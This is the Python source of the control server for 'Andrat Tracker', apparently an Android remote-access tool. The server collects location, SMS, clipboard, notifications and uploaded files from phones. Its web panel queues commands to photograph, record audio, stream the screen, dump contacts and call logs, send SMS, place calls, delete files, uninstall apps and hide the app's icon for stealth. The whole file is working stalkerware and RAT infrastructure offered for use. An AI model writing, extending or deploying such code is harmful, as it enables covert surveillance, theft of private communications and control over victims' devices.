#!/usr/bin/env python3
"""Andrat Tracker control server — stdlib only, unified single-page panel.

Run:  python3 server/server.py [--port 8765] [--host 0.0.0.0]
Panel: http://localhost:8765/

Phone API:
  POST /api/telemetry   {deviceId, type, ts, location?, accessibilityEvents?, notifications?, ...}
  GET  /api/commands?deviceId=... -> {"commands":[...]} (pops queue)
  POST /api/upload      {deviceId, kind, name, ts, dataBase64? | dataJson?}
  GET  /api/state       devices + history for the panel
  GET  /api/uploads     file listing under server/uploads/
Uploads land in server/uploads/<deviceId>/<name>.
"""
import argparse, base64, json, mimetypes, os, socket, struct, threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, unquote, urlparse

HERE = os.path.dirname(os.path.abspath(__file__))
UPLOADS = os.path.join(HERE, "uploads")
os.makedirs(UPLOADS, exist_ok=True)

lock = threading.Lock()
devices = {}   # deviceId -> last telemetry
queues = {}    # deviceId -> [commands]
history = []   # newest first
last_frame = {}  # deviceId -> (ts, jpeg bytes) for live stream

# ---------- minimal MQTT 3.1.1 broker (CONNECT/SUBSCRIBE/PUBLISH QoS0/PINGREQ) ----------
mqtt_clients = []  # (sock, [topic filters])


def _mqtt_packet(header, payload):
    out = bytearray([header])
    rem = len(payload)
    while True:
        digit = rem % 128; rem //= 128
        if rem: out.append(digit | 0x80)
        else: out.append(digit); break
    return bytes(out) + payload


def _mqtt_str(s):
    b = s.encode(); return struct.pack(">H", len(b)) + b


def mqtt_publish(topic, payload):
    data = _mqtt_str(topic) + payload.encode()
    for sock, filters in list(mqtt_clients):
        if any(topic == f or (f.endswith("#") and topic.startswith(f[:-1])) or
               (f.endswith("/#") and topic.startswith(f[:-1])) for f in filters):
            try: sock.sendall(_mqtt_packet(0x30, data))
            except OSError: pass


def _read_remaining(conn):
    mult, value = 1, 0
    while True:
        digit = conn.recv(1)[0]; value += (digit & 127) * mult
        if not digit & 128: return value
        mult *= 128


def mqtt_handle(conn):
    filters = []
    try:
        while True:
            first = conn.recv(1)
            if not first: break
            remaining = _read_remaining(conn)
            payload = b""
            while len(payload) < remaining: payload += conn.recv(remaining - len(payload))
            ptype = first[0] & 0xF0
            if ptype == 0x10:  # CONNECT -> CONNACK
                conn.sendall(_mqtt_packet(0x20, b"\x00\x00"))
            elif ptype == 0x80:  # SUBSCRIBE (header 0x82, QoS bit masked out)
                pid = struct.unpack(">H", payload[:2])[0]
                ln = struct.unpack(">H", payload[2:4])[0]
                topic = payload[4:4 + ln].decode()
                filters.append(topic)
                mqtt_clients.append((conn, filters))
                conn.sendall(_mqtt_packet(0x90, struct.pack(">HB", pid, 0)))
            elif ptype == 0x30:  # PUBLISH -> fan out to subscribers
                ln = struct.unpack(">H", payload[:2])[0]
                topic = payload[2:2 + ln].decode()
                body = payload[2 + ln:].decode(errors="replace")
                log_event("mqtt", topic, body[:120])
                mqtt_publish(topic, body)
                if topic.endswith("/telemetry"):
                    try:
                        with lock: devices[topic.split("/")[1]] = json.loads(body)
                    except Exception: pass
            elif ptype == 0xC0:  # PINGREQ
                conn.sendall(_mqtt_packet(0xD0, b""))
            elif ptype == 0xE0:  # DISCONNECT
                break
    except (OSError, IndexError, struct.error):
        pass
    finally:
        mqtt_clients[:] = [(s, f) for s, f in mqtt_clients if s is not conn]
        try: conn.close()
        except OSError: pass


def start_mqtt(port):
    def run():
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("0.0.0.0", port)); srv.listen(8)
        print(f"MQTT broker on :{port}")
        while True:
            conn, _ = srv.accept()
            threading.Thread(target=mqtt_handle, args=(conn,), daemon=True).start()
    threading.Thread(target=run, daemon=True).start()


def log_event(kind, device_id, detail):
    history.insert(0, {"kind": kind, "device": device_id, "detail": detail})
    del history[80:]


class Handler(BaseHTTPRequestHandler):
    def _json(self, obj, code=200):
        body = json.dumps(obj).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers(); self.wfile.write(body)

    def _read_json(self):
        n = int(self.headers.get("Content-Length", 0) or 0)
        return json.loads(self.rfile.read(n) or b"{}")

    def do_POST(self):
        path = urlparse(self.path).path
        try: data = self._read_json()
        except Exception as e: return self._json({"error": str(e)}, 400)

        if path == "/api/telemetry":
            did = data.get("deviceId", "unknown")
            with lock: devices[did] = data
            loc = data.get("location") or {}
            detail = data.get("type", "telemetry")
            if loc: detail += f"  lat={loc.get('lat')} lng={loc.get('lng')} acc={loc.get('accuracy')}"
            if data.get("accessibilityEvents"): detail += f"  a11y={len(data['accessibilityEvents'])}"
            if data.get("notifications"): detail += f"  notifs={len(data['notifications'])}"
            if data.get("from"): detail += f"  SMS from {data['from']}: {str(data.get('body',''))[:80]}"
            if data.get("clipboard"): detail += f"  clipboard: {str(data['clipboard'])[:80]}"
            log_event("telemetry", did, detail)
            return self._json({"ok": True})

        if path == "/api/frame":
            did = data.get("deviceId", "unknown")
            try:
                last_frame[did] = (data.get("ts", 0), base64.b64decode(data.get("dataBase64", "")))
            except Exception: pass
            return self._json({"ok": True})

        if path == "/api/upload":
            did = data.get("deviceId", "unknown")
            name = os.path.basename(data.get("name") or f"{data.get('kind','file')}.bin")
            d = os.path.join(UPLOADS, did); os.makedirs(d, exist_ok=True)
            if "dataBase64" in data:
                with open(os.path.join(d, name), "wb") as f: f.write(base64.b64decode(data["dataBase64"]))
            else:
                with open(os.path.join(d, name), "w") as f: json.dump(data.get("dataJson"), f, indent=1)
            log_event("upload", did, f"{data.get('kind')} -> {name}")
            return self._json({"ok": True})

        if path == "/queue":
            did = (data.get("device_id") or "").strip() or "all"
            cmd = {"type": data.get("type")}
            for k in ("to", "body", "number", "value", "path", "package"):
                if data.get(k): cmd[k] = data[k]
            with lock:
                targets = list(queues.keys()) if did == "all" else [did]
                for t in targets: queues.setdefault(t, []).append(cmd)
            log_event("command", did, str(cmd))
            # Push instantly over MQTT too (phones poll as fallback).
            if did != "all":
                mqtt_publish(f"andrat/{did}/commands", json.dumps(cmd))
            return self._json({"ok": True})

        return self._json({"error": "not found"}, 404)

    def do_GET(self):
        u = urlparse(self.path)
        if u.path == "/api/commands":
            did = parse_qs(u.query).get("deviceId", [""])[0]
            with lock: cmds = queues.pop(did, [])
            return self._json({"commands": cmds})
        if u.path == "/api/state":
            with lock: return self._json({"devices": devices, "history": history})
        if u.path == "/api/uploads":
            out = []
            for root, _, files in os.walk(UPLOADS):
                for fn in files:
                    p = os.path.join(root, fn)
                    out.append({"path": os.path.relpath(p, UPLOADS),
                                "size": os.path.getsize(p),
                                "mtime": int(os.path.getmtime(p))})
            out.sort(key=lambda x: -x["mtime"])
            return self._json(out[:100])
        if u.path.startswith("/uploads/"):
            rel = unquote(u.path[len("/uploads/"):])
            full = os.path.normpath(os.path.join(UPLOADS, rel))
            if full.startswith(UPLOADS) and os.path.isfile(full):
                body = open(full, "rb").read()
                self.send_response(200)
                self.send_header("Content-Type", mimetypes.guess_type(full)[0] or "application/octet-stream")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers(); self.wfile.write(body); return
            return self._json({"error": "not found"}, 404)
        if u.path.startswith("/live/"):
            did = unquote(u.path[len("/live/"):])
            self.send_response(200)
            self.send_header("Content-Type", "multipart/x-mixed-replace; boundary=frame")
            self.end_headers()
            try:
                while True:
                    frame = last_frame.get(did)
                    if frame and frame[1]:
                        self.wfile.write(b"--frame\r\nContent-Type: image/jpeg\r\n"
                                         b"Content-Length: " + str(len(frame[1])).encode() + b"\r\n\r\n"
                                         + frame[1] + b"\r\n")
                        self.wfile.flush()
                    import time; time.sleep(0.5)
            except (BrokenPipeError, ConnectionResetError):
                pass
            return
        if u.path in ("/", "/index.html"): return self._dashboard()
        return self._json({"error": "not found"}, 404)

    def _dashboard(self):
        html = r"""<!doctype html><meta charset=utf-8><title>Andrat Tracker</title>
<style>
body{font-family:system-ui;background:#0f1115;color:#e8eaed;margin:0;padding:24px}
h1{margin-top:0} h2{margin-top:28px;border-bottom:1px solid #333;padding-bottom:4px}
input,select,button{padding:9px 12px;margin:4px;border-radius:8px;border:1px solid #444;background:#1a1d24;color:#e8eaed}
button{cursor:pointer;background:#1f6feb;border-color:#1f6feb;font-weight:600}
button:hover{background:#388bfd} button.warn{background:#9e6a03;border-color:#9e6a03}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(170px,1fr));gap:8px;max-width:900px}
.card{background:#171a21;border:1px solid #2a2e38;border-radius:12px;padding:16px;max-width:900px}
li{margin:4px 0} code{color:#7ee787} .muted{color:#9aa0a6}
</style>
<h1>📡 Andrat Tracker — Control Panel</h1>
<p class="muted">One panel for every device. Commands are queued and picked up on the phone's next poll (≤15s).</p>
<label>Device: <select id=dev><option value="">— waiting for a device —</option></select></label>
<div id=overview class=card>Waiting for telemetry… install the APK, grant permissions, tap <b>Start tracking</b>.</div>

<h2>🎥 Capture</h2><div class=grid>
<button onclick="q('photo')">📸 Take photo</button>
<button onclick="q('record_audio')">🎙 Record audio (5s)</button>
<button onclick="q('screenshot')">🖼 Screenshot</button>
<button onclick="q('location')">📍 Location now</button>
<button onclick="q('vibrate')">📳 Vibrate</button>
<button onclick="q('ring')">🔔 Ring</button>
<button onclick="q('start_stream')">🎬 Start live stream</button>
<button onclick="q('stop_stream')">⏹ Stop stream</button>
<button onclick="window.open('/live/'+selected)">👁 View live screen</button>
</div>

<h2>🗂 Data dump</h2><div class=grid>
<button onclick="q('get_sms')">SMS inbox</button>
<button onclick="q('get_contacts')">Contacts</button>
<button onclick="q('get_calllog')">Call log</button>
<button onclick="q('get_installed_apps')">Installed apps</button>
<button onclick="q('get_usage_stats')">App usage (24h)</button>
<button onclick="q('get_clipboard')">Clipboard</button>
</div>

<h2>📁 Files</h2>
<input id=fpath placeholder="/storage/emulated/0/Download" size=40>
<button onclick="q('list_files',{path:val('fpath')||'/storage/emulated/0'})">List files</button>
<button onclick="q('download_file',{path:val('fpath')})">Download file</button>
<button class=warn onclick="q('delete_file',{path:val('fpath')})">Delete file</button>

<h2>📲 Apps & messages</h2>
<input id=pkg placeholder="package, e.g. com.whatsapp" size=30>
<button onclick="q('open_app',{package:val('pkg')})">Open app</button>
<button onclick="q('uninstall_app',{package:val('pkg')})">Uninstall app</button>
<br><input id=sms_to placeholder="SMS to (number)"><input id=sms_body placeholder="SMS body">
<button onclick="q('send_sms',{to:val('sms_to'),body:val('sms_body')})">Send SMS</button>
<input id=callnum placeholder="Call number"><button onclick="q('call',{number:val('callnum')})">Make call</button>

<h2>⚙ Control</h2><div class=grid>
<button onclick="q('disable_camera')">Disable camera (admin)</button>
<button onclick="q('set_brightness',{value:'255'})">Brightness max</button>
<button onclick="q('set_brightness',{value:'30'})">Brightness low</button>
<button onclick="q('lock')">🔒 Lock screen</button>
<button class=warn onclick="q('kiosk')">Kiosk lock-task</button>
<button onclick="q('hide_icon')">Hide icon (stealth)</button>
<button onclick="q('show_icon')">Show icon</button>
<button onclick="q('ping')">Ping</button>
</div>

<h2>⬇ Uploads</h2><ul id=uploads><li class=muted>None yet.</li></ul>
<h2>🕒 Live event log</h2><ul id=log></ul>

<script>
let selected = localStorage.getItem('andrat_dev') || '';
const val = id => document.getElementById(id).value.trim();
async function q(type, extra={}) {
  if (!selected) return alert('No device selected yet.');
  const r = await fetch('/queue', {method:'POST', headers:{'Content-Type':'application/json'},
    body: JSON.stringify({device_id: selected, type, ...extra})});
  if (r.ok) alert('Queued: ' + type); else alert('Queue failed');
}
async function refresh() {
  const s = await (await fetch('/api/state')).json();
  const ids = Object.keys(s.devices);
  const sel = document.getElementById('dev');
  if (sel.options.length !== ids.length || [...sel.options].some((o,i)=>o.value!==ids[i])) {
    sel.innerHTML = ids.map(id=>`<option value="${id}">${id.slice(0,13)}…</option>`).join('');
  }
  if (!ids.includes(selected) && ids.length) { selected = ids[0]; localStorage.setItem('andrat_dev', selected); }
  sel.value = selected;
  const d = s.devices[selected];
  document.getElementById('overview').innerHTML = d ? (() => {
    const l = d.location || {};
    return `<b>${d.model||'?'}</b> &nbsp; Android ${d.android||'?'} &nbsp; 🔋 ${d.battery??'-'}%
      &nbsp; <a href="https://maps.google.com/?q=${l.lat},${l.lng}" target=_blank>📍 ${l.lat??'—'}, ${l.lng??'—'}</a>
      <span class=muted>(acc ${l.accuracy??'-'}m)</span><br>
      <span class=muted>Last report: ${new Date(d.ts).toLocaleString()}</span>`;
  })() : 'Waiting for telemetry…';
  document.getElementById('log').innerHTML =
    s.history.map(h=>`<li><b>${h.kind}</b> <code>${h.device.slice(0,13)}…</code> — ${h.detail}</li>`).join('');
  const ups = await (await fetch('/api/uploads')).json();
  document.getElementById('uploads').innerHTML = ups.length
    ? ups.map(u=>`<li><a href="/uploads/${encodeURI(u.path)}">${u.path}</a> <span class=muted>${(u.size/1024).toFixed(1)} KB</span></li>`).join('')
    : '<li class=muted>None yet.</li>';
}
document.getElementById('dev').addEventListener('change', e => {
  selected = e.target.value; localStorage.setItem('andrat_dev', selected); refresh();
});
setInterval(refresh, 3000); refresh();
</script>"""
        body = html.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers(); self.wfile.write(body)

    def log_message(self, *a): pass


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8765)
    ap.add_argument("--mqtt-port", type=int, default=1883)
    ap.add_argument("--host", default="0.0.0.0")
    args = ap.parse_args()
    print(f"Andrat server on http://{args.host}:{args.port}/  (unified control panel)")
    if args.mqtt_port: start_mqtt(args.mqtt_port)
    ThreadingHTTPServer((args.host, args.port), Handler).serve_forever()


if __name__ == "__main__":
    main()
